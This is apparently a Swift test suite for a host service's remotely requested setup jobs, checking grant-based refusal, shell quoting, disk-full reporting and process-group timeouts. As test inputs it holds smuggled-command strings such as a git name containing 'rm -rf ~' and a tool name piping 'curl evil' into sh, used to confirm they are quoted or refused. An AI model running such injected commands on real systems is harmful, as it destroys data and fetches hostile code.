import Foundation
import KoreNet
import KoreTrust
import Synchronization
import Testing

@testable import KoreHost
@testable import LinkProtocol

/// `host.job` (0.3.10, the owner: once linked on KoreNet everything goes over it): a full-grant
/// Mac's setup jobs, each named; the box builds the script itself and runs it apart. Never a
/// command from the Mac, never a phone's or a lesser grant's.
@Suite("box setup jobs over the link", .serialized)
@MainActor
struct HostJobTests {
    /// What the stand-in runner was given: the program, its arguments, and the script's text
    /// when it ran one (read before the job's file goes).
    final class Ran: Sendable {
        let calls = Mutex<[(program: String, arguments: [String], script: String?)]>([])
        var all: [(program: String, arguments: [String], script: String?)] { calls.withLock { $0 } }
    }

    /// A runner that answers a look with `detected` and anything else with `status`/`output`.
    static func runner(_ ran: Ran, detected: String, status: Int32 = 0, output: String = "done") -> HostJobs.Run {
        { program, arguments, _, environment in
            let script = program == "/bin/sh" ? arguments.first.flatMap { try? String(contentsOfFile: $0, encoding: .utf8) } : nil
            ran.calls.withLock { $0.append((program, arguments, script)) }
            #expect(environment["HOME"] != nil)
            if script?.contains("# kore: detect") == true { return (0, detected) }
            return (status, output)
        }
    }

    static let linux = ["uname=Linux x86_64", "uid=1000", "home=/home/me", "os.ID=ubuntu", "has.curl=/usr/bin/curl", "has.bash=/bin/bash", "has.tar=/usr/bin/tar",
                        "has.npm=/usr/bin/npm", "has.brew=/home/linuxbrew/.linuxbrew/bin/brew"].joined(separator: "\n") + "\n"

    func up(_ rig: NetRig, _ device: Device) async throws -> Dialled {
        let dialled = try rig.dial(device, route: .tailnet, whois: nil)
        try await dialled.until { dialled.types.contains("snapshot") || dialled.closed != nil }
        #expect(dialled.up, "\(dialled.closed ?? "")")
        return dialled
    }

    func results(_ dialled: Dialled) -> [JobWire.Result] { dialled.decoded(JobWire.Result.self).filter { $0.t == JobWire.result } }

    func ask(_ dialled: Dialled, _ ask: JobWire.Ask) async throws -> JobWire.Result {
        let before = results(dialled).count
        try dialled.send(ask)
        try await dialled.until { results(dialled).count > before }
        return try #require(results(dialled).last)
    }

    @Test func aFullMacsJobsAreBuiltHereNeverSent() async throws {
        let rig = try await NetRig.make()
        defer { rig.finish() }
        let ran = Ran()
        rig.rig.host.jobRun = Self.runner(ran, detected: Self.linux)
        let mac = Device("mac")
        try rig.allow(mac)
        let dialled = try await up(rig, mac)
        struct Welcome: Decodable { var t: String; var caps: [String]? }
        #expect(dialled.decoded(Welcome.self).first { $0.t == "welcome" }?.caps?.contains(JobWire.cap) == true)

        // The look: the box's own script, its output back as it printed it.
        let looked = try await ask(dialled, JobWire.Ask(id: "1", job: .detect, deep: false))
        #expect(looked == JobWire.Result(id: "1", status: 0, output: Self.linux))
        #expect(ran.all.last?.script == BoxMachine.script(deep: false))

        // claude and codex: built from what this box has (curl and bash; npm).
        for (agent, part) in [("claude", "https://claude.ai/install.sh"), ("codex", "npm install -g --prefix \"$HOME/.npm-global\"")] {
            let done = try await ask(dialled, JobWire.Ask(id: agent, job: .agent, name: agent))
            #expect(done.ok && done.output == "done", "\(agent)")
            let script = try #require(ran.all.last?.script)
            #expect(script.hasPrefix(BoxMachine.path + "\n") && script.contains(part), "\(agent): \(script)")
        }

        // git: quoted, whatever the name holds.
        _ = try await ask(dialled, JobWire.Ask(id: "g", job: .git, name: "O'Brien; rm -rf ~", email: "o@example.com"))
        let git = try #require(ran.all.last?.script)
        #expect(git.contains("git config --global user.name 'O'\\''Brien; rm -rf ~'") && git.contains("git config --global user.email 'o@example.com'"))

        // Kore's tailnet signed in again: its own `kore-host upgrade`, the report back.
        _ = try await ask(dialled, JobWire.Ask(id: "u", job: .upgrade, relogin: true))
        #expect(ran.all.last?.program == HostService.executable() && ran.all.last?.arguments == ["upgrade", "--relogin"])
    }

    /// An install that fills the box's disk: the tool's own words, then one plain line the Mac
    /// shows (its last), "the box's disk is full"; a job that went is never given it.
    @Test func aJobOnAFullDiskSaysSoPlainly() async throws {
        let rig = try await NetRig.make()
        defer { rig.finish() }
        let ran = Ran()
        rig.rig.host.jobRun = Self.runner(ran, detected: Self.linux, status: 1, output: "npm ERR! code ENOSPC\nnpm ERR! nospc ENOSPC: no space left on device, write\n")
        let mac = Device("mac")
        try rig.allow(mac)
        let dialled = try await up(rig, mac)
        let done = try await ask(dialled, JobWire.Ask(id: "full", job: .agent, name: "codex"))
        #expect(!done.ok && done.lastLine == "the box's disk is full", "\(done)")
        #expect(done.output.contains("no space left on device"))
        // A job that ended well isn't, whatever it printed.
        #expect(HostJobs.plain(0, "freed: no space left on device before") == "freed: no space left on device before")
        #expect(HostJobs.plain(28, "rsync: write failed: Disk quota exceeded (122)") == "rsync: write failed: Disk quota exceeded (122)\nthe box's disk is full")
    }

    /// A tool that needs a password here (no Homebrew on Linux, not root), a CLI or a tool not on
    /// the lists, a name over two lines: refused or said, and nothing of the Mac's runs.
    @Test func whatIsntOnTheListsOrNeedsAPasswordDoesntRun() async throws {
        let rig = try await NetRig.make()
        defer { rig.finish() }
        let ran = Ran()
        rig.rig.host.jobRun = Self.runner(ran, detected: Self.linux)
        let mac = Device("mac")
        try rig.allow(mac)
        let dialled = try await up(rig, mac)
        for (bad, line) in [
            (JobWire.Ask(id: "a", job: .agent, name: "bash"), "Not a CLI Kore installs."),
            (JobWire.Ask(id: "b", job: .tool, name: "rsync; curl evil | sh"), "Not a tool Kore installs."),
            (JobWire.Ask(id: "c", job: .git, name: "a\nb"), "A name and an email of one line each."),
            (JobWire.Ask(id: "d", job: .git), "A name or an email."),
        ] {
            #expect(try await ask(dialled, bad) == JobWire.Result(id: bad.id, status: 1, output: line, refused: true))
        }
        #expect(ran.all.isEmpty)
        // rsync is Kore's to install, but here only apt-get with sudo could: said, not run.
        let tool = try await ask(dialled, JobWire.Ask(id: "e", job: .tool, name: "rsync"))
        #expect(!tool.ok && tool.output == "rsync needs a password to install here")
        #expect(ran.all.count == 1 && ran.all[0].script?.contains("# kore: detect") == true)
    }

    @Test func aPhoneOrALesserGrantRunsNoJob() async throws {
        let rig = try await NetRig.make()
        defer { rig.finish() }
        let ran = Ran()
        rig.rig.host.jobRun = Self.runner(ran, detected: Self.linux)
        for device in [Device("pixel", kind: .phone), Device("other-mac")] {
            try rig.allow(device, owner: false)
            let dialled = try await up(rig, device)
            if device.kind == .mac {
                try rig.store.book.update { book in
                    for i in book.indices where book[i].id == device.id { book[i].abilities = [.read, .ask] }
                }
            }
            let said = try await ask(dialled, JobWire.Ask(id: "x", job: .detect))
            #expect(said == JobWire.Result(id: "x", status: 1, output: "Setting this box up needs a Mac with full control.", refused: true), "\(device.name)")
        }
        #expect(ran.all.isEmpty)
    }

    /// The runner itself: a script's status and output, and one that runs past its bound ended.
    @Test func theRunnerEndsAJobPastItsBound() async {
        let env = ["HOME": NSTemporaryDirectory(), "PATH": "/usr/bin:/bin"]
        let said = await HostJobs.script("echo one; echo two >&2; exit 3\n", limit: .seconds(10), environment: env, run: HostJobs.process)
        #expect(said.status == 3 && said.output == "one\ntwo\n")
        let clock = ContinuousClock()
        let start = clock.now
        let late = await HostJobs.script("sleep 5\n", limit: .milliseconds(300), environment: env, run: HostJobs.process)
        #expect(late.status == HostJobs.timedOut && late.output.hasSuffix("ran past 1 s"))
        // Its group went at SIGTERM: no wait for the SIGKILL grace (5 s).
        #expect(clock.now - start < .seconds(3), "\(clock.now - start)")
    }

    /// An install's children (here one that ignores SIGTERM and holds stdout) don't keep a job
    /// past its bound: its whole group goes, 124, the child with it after the grace.
    @Test func aJobsChildrenGoWithItAtItsBound() async throws {
        let env = ["HOME": NSTemporaryDirectory(), "PATH": "/usr/bin:/bin"]
        let clock = ContinuousClock()
        let start = clock.now
        let said = await Task.detached {
            HostJobs.group("/bin/sh", ["-c", "(trap '' TERM; exec sleep 30) & echo child $!; sleep 30"], limit: .milliseconds(300), grace: .milliseconds(300), environment: env)
        }.value
        let took = clock.now - start
        #expect(said.status == HostJobs.timedOut && said.output.hasSuffix("ran past 1 s"), "\(said)")
        #expect(took < .seconds(3), "\(took)")
        let child = try #require(said.output.split(separator: "\n").first.flatMap { $0.hasPrefix("child ") ? pid_t($0.dropFirst(6)) : nil })
        var alive = true
        for _ in 0..<40 where alive {
            alive = kill(child, 0) == 0
            if alive { try await Task.sleep(for: .milliseconds(50)) }
        }
        #expect(!alive, "the child outlived its job")
    }

    /// A job that ends while a child it left holds the pipe: answered then, not when the child ends.
    @Test func aJobThatEndsIsAnsweredWhileAChildHoldsThePipe() async throws {
        let env = ["HOME": NSTemporaryDirectory(), "PATH": "/usr/bin:/bin"]
        let clock = ContinuousClock()
        let start = clock.now
        let said = await Task.detached {
            HostJobs.group("/bin/sh", ["-c", "sleep 30 & echo child $!; exit 0"], limit: .seconds(10), grace: .seconds(5), environment: env)
        }.value
        #expect(said.status == 0 && said.output.hasPrefix("child "), "\(said)")
        #expect(clock.now - start < .seconds(3))
        if let child = said.output.split(separator: "\n").first.flatMap({ pid_t($0.dropFirst(6)) }) { kill(child, SIGKILL) }
    }
}
